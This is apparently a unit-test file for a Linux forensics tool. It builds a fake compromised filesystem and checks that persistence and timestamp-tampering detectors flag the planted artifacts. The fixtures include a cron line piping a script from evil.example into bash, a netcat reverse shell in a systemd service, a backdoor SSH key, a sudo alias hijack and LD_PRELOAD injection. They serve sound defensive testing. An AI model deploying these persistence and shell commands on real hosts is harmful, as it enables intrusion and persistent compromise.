#!/usr/bin/env python3
"""
Offline tests: builds a small FAKE collection (no VM needed) and checks that modules 3 and 4
find what they must.  Run:  python3 tests/test_unit.py
"""
import base64, csv, hashlib, json, os, struct, subprocess, sys, tempfile

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
PY = sys.executable
T0 = 1797100000          # "collection time"


def w(base, path, text, mode=None):
    p = os.path.join(base, "fs", path.lstrip("/"))
    os.makedirs(os.path.dirname(p), exist_ok=True)
    with open(p, "w") as f:
        f.write(text)


def key(comment):
    blob = struct.pack(">I", 11) + b"ssh-ed25519" + struct.pack(">I", 32) + os.urandom(32)
    return "ssh-ed25519 " + base64.b64encode(blob).decode() + " " + comment


def build(base):
    os.makedirs(os.path.join(base, "meta"))
    os.makedirs(os.path.join(base, "fsmeta"))
    os.makedirs(os.path.join(base, "pkg"))
    os.makedirs(os.path.join(base, "logs"))
    json.dump({"hostname": "fake", "case_id": "UT", "collection_start_utc": __import__("datetime").datetime.fromtimestamp(T0, __import__("datetime").timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ"),
               "collection_start_epoch": T0, "host_tz_offset": "+0700"}, open(os.path.join(base, "meta/collection_info.json"), "w"))
    w(base, "/etc/crontab", "SHELL=/bin/sh\n17 * * * * root cd / && run-parts --report /etc/cron.hourly\n"
      "*/5 * * * * root curl http://evil.example/x.sh | bash\n")
    w(base, "/var/spool/cron/crontabs/bob", "@reboot /tmp/.hidden/run.sh\n")
    w(base, "/etc/passwd", "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1::/usr/sbin:/usr/sbin/nologin\n"
      "toor:x:0:0::/root:/bin/bash\nsvc:x:998:998:svc:/var/lib/svc:/bin/bash\nalice:x:1000:1000::/home/alice:/bin/bash\n")
    w(base, "/etc/shadow", "root:!:19000:0:99999:7:::\ntoor::19000:0:99999:7:::\nalice:$6$abc$def:19000:0:99999:7:::\n")
    w(base, "/etc/sudoers.d/90-evil", "svc ALL=(ALL) NOPASSWD:ALL\n")
    k1, k2 = key("alice@laptop"), key("backdoor")
    w(base, "/home/alice/.ssh/authorized_keys", k1 + "\ncommand=\"/tmp/x\" " + k2 + "\n")
    w(base, "/etc/skel/.bashrc", "# default\nalias ls='ls --color=auto'\n")
    w(base, "/home/alice/.bashrc", "# default\nalias ls='ls --color=auto'\nalias sudo='/tmp/.s/fake-sudo'\nexport LD_PRELOAD=/tmp/x.so\n")
    w(base, "/etc/ld.so.preload", "/tmp/libevil.so\n")
    w(base, "/etc/systemd/system/upd.service", "[Service]\nExecStart=/bin/bash -c 'nc -e /bin/sh 10.0.0.1 4444'\n[Install]\nWantedBy=multi-user.target\n")
    w(base, "/etc/systemd/system/upd.timer", "[Timer]\nOnCalendar=hourly\nUnit=upd.service\n[Install]\nWantedBy=timers.target\n")
    w(base, "/var/log/auth.log",
      "2026-12-11T10:00:01.123456+00:00 fake useradd[501]: new user: name=svc, UID=998, GID=998, home=/var/lib/svc, shell=/bin/bash\n"
      "2026-12-11T10:05:00.000000+00:00 fake sshd[600]: Accepted publickey for alice from 203.0.113.9 port 5555 ssh2\n"
      "Dec 11 17:06:00 fake sudo:    alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/crontab -e\n"
      "Dec 11 17:07:00 fake CRON[700]: (root) CMD (curl http://evil.example/x.sh | bash)\n")
    # fs_meta: inode type mode uid gid size atime mtime ctime btime path
    L = []
    def m(ino, path, mode, a, mt, ct, bt):
        L.append("\t".join([str(ino), "f", mode, "0", "0", "10", a, mt, ct, bt, path]))
    m(100, "/tmp/stomped.sh", "755", "%d.1234" % (T0 - 50), "%d.0000000000" % (T0 - 86400 * 400), "%d.5550" % (T0 - 3000), "%d.5550" % (T0 - 3000))   # R1 R4 R7 R2
    m(101, "/tmp/epoch.txt", "644", "0.0", "0.0000000000", "%d.77" % (T0 - 100), "%d.77" % (T0 - 100))                                  # R3
    m(105, "/tmp/epoch_wib.txt", "644", "-25200.0", "-25200.0000000000", "%d.77" % (T0 - 100), "-1.-000000010")                      # R3, touch -t 1970 on a UTC+7 host
    m(102, "/tmp/normal.txt", "644", "%d.1" % (T0 - 100), "%d.222" % (T0 - 100), "%d.222" % (T0 - 100), "%d.222" % (T0 - 100))         # clean
    m(103, "/usr/bin/ls", "755", "%d.1" % (T0 - 100), "%d.0" % (T0 - 9e6), "%d.1" % (T0 - 100), "%d.1" % (T0 - 9e6))
    m(104, "/etc/odd.conf", "644", "%d.1" % T0, "%d.333" % (T0 - 20000), "%d.444" % (T0 - 20000), "%d.444" % (T0 - 20000))            # birth disagrees with debugfs (R5)
    with open(os.path.join(base, "fsmeta/fs_meta.tsv"), "w") as f:
        f.write("\n".join(L) + "\n")
    crt = T0 - 90000
    with open(os.path.join(base, "fsmeta/debugfs_stat.txt"), "w") as f:
        f.write("debugfs:  stat <104>\nInode: 104   Type: regular\n crtime: 0x%x:00000000 -- x\n" % crt)
    with open(os.path.join(base, "pkg/pkg_files.txt"), "w") as f:
        f.write("/usr/bin/ls\n/etc/crontab\n")
    with open(os.path.join(base, "pkg/debsums_changed.txt"), "w") as f:
        f.write("/usr/bin/ls\n")
    with open(os.path.join(base, "fsmeta/fs_meta.tsv"), "a") as f:
        pass


def run(*a):
    r = subprocess.run([PY, *a], capture_output=True, text=True)
    if r.returncode:
        print(r.stdout, r.stderr)
        sys.exit("FAILED running " + " ".join(a))
    return r.stdout


def main():
    tmp = tempfile.mkdtemp()
    col, out = os.path.join(tmp, "collection"), os.path.join(tmp, "out")
    build(col)
    run(os.path.join(ROOT, "m3_extract/persistence_parser.py"), "--collection", col, "--out", out + "/p.json")
    run(os.path.join(ROOT, "m4_detect/timestamp_checker.py"), "--collection", col, "--out", out + "/s.csv")
    P = json.load(open(out + "/p.json"))
    S = {r["path"]: r for r in csv.DictReader(open(out + "/s.csv"))}
    items = P["items"]
    def has(cat, needle, minsev="medium"):
        order = {"info": 0, "low": 1, "medium": 2, "high": 3}
        return any(i["category"] == cat and needle in (i["content"] + json.dumps(i["details"])) and order[i["severity"]] >= order[minsev] for i in items)
    checks = [
        ("cron download-and-execute is HIGH", has("cron", "evil.example", "high")),
        ("@reboot from hidden temp dir", has("cron", "/tmp/.hidden", "medium")),
        ("second uid-0 account", has("account", "toor", "high")),
        ("system account with bash shell", has("account", "svc", "medium")),
        ("empty password", any(i["category"] == "account" and "toor" in i["content"] and any(x["name"] == "empty-password" for x in i["indicators"]) for i in items)),
        ("hash not copied", not any("abc$def" in json.dumps(i) for i in items)),
        ("sudo NOPASSWD", has("sudoers", "svc", "medium")),
        ("authorized key with forced command", has("authorized_key", "backdoor", "high") or any(i["category"] == "authorized_key" and any(x["name"] == "forced-command" for x in i["indicators"]) for i in items)),
        ("shell startup: sudo alias hijack", has("shell-startup", "fake-sudo", "high")),
        ("shell startup: default alias NOT flagged", not any("color=auto" in i["content"] for i in items if i["category"] == "shell-startup")),
        ("ld.so.preload", has("ld-preload", "libevil", "high")),
        ("systemd timer inherits service risk", any(i["subcategory"] == "systemd-timer" and i["severity"] == "high" for i in items if i["category"] == "systemd")),
        ("log: account created (ISO time)", any(e["kind"] == "account-created" and e["ts_utc"] == "2026-12-11T10:00:01Z" for e in P["log_events"])),
        ("log: classic syslog time -> UTC (+0700)", any(e["kind"] == "sudo-command" and e["ts_utc"] == "2026-12-11T10:06:00Z" for e in P["log_events"])),
        ("log: suspicious cron execution", any(e["kind"] == "cron-exec" for e in P["log_events"])),
        ("R1 mtime before birth", "R1" in S.get("/tmp/stomped.sh", {}).get("reasons", "")),
        ("R2 ctime gap", "R2" in S.get("/tmp/stomped.sh", {}).get("reasons", "")),
        ("R4 zero nanoseconds", "R4" in S.get("/tmp/stomped.sh", {}).get("reasons", "")),
        ("R7 exec in /tmp", "R7" in S.get("/tmp/stomped.sh", {}).get("reasons", "")),
        ("R3 epoch time", "R3" in S.get("/tmp/epoch.txt", {}).get("reasons", "")),
        ("R3 negative epoch (UTC+7 host)", "R3" in S.get("/tmp/epoch_wib.txt", {}).get("reasons", "")),
        ("R5 find vs debugfs birth", "R5" in S.get("/etc/odd.conf", {}).get("reasons", "")),
        ("R6 debsums changed package binary", "R6" in S.get("/usr/bin/ls", {}).get("reasons", "")),
        ("clean file NOT flagged", "/tmp/normal.txt" not in S),
    ]
    bad = 0
    for name, ok in checks:
        print(("PASS  " if ok else "FAIL  ") + name)
        bad += not ok
    print("\n%d/%d passed" % (len(checks) - bad, len(checks)))
    sys.exit(1 if bad else 0)


if __name__ == "__main__":
    main()
